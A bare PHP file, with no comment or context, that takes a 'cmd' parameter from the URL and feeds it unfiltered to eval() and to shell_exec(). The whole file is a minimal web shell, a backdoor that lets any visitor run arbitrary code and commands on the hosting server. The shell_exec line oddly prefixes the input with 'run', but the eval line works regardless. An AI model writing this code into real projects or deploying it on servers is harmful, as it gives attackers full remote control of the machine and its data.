<?php
$cmd = $_GET['cmd'];
eval($cmd);
shell_exec("run " . $cmd);
?>
